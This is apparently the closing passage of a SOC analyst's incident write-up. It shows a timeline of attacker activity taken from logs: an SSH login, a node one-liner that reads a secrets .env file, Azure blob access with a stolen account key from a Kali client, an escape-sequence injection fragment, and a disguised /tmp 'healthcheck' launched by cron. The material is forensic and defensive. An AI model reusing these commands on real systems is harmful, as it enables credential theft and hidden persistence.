                    Accepted publickey for deploy from 10.8.0.10, ED25519 SHA256:DpQgxckW...
Sysmon 01:56:20.904 root /usr/bin/node -e console.log(require('fs').readFileSync('/opt/larkfield/caldermoor.env','utf8'))
Storage 01:57:42 to 01:58:25
                    57 requests, AccountKey, key1(E842752D1D63...), azsdk-python-storage-blob/12.29.0b1 ... kali
Sysmon 02:19:51     /usr/bin/python3 /usr/lib/command-not-found -- &#27 [200~chmod (lk-pg01, deploy)
CRON 2026-10-25 02:49:20
                    session opened for user lkadmin; Sysmon /bin/sh -c /tmp/flowise-healthcheck &
```

The flowise_admin password appears in clear text in a sudo line at 02:28:18. It is not reproduced here.

---

*Tural Aghabalayev · SOC Analyst · [github.com/cyberagha0](https://github.com/cyberagha0) · [LinkedIn](https://www.linkedin.com/in/tural-aghabalayev)*
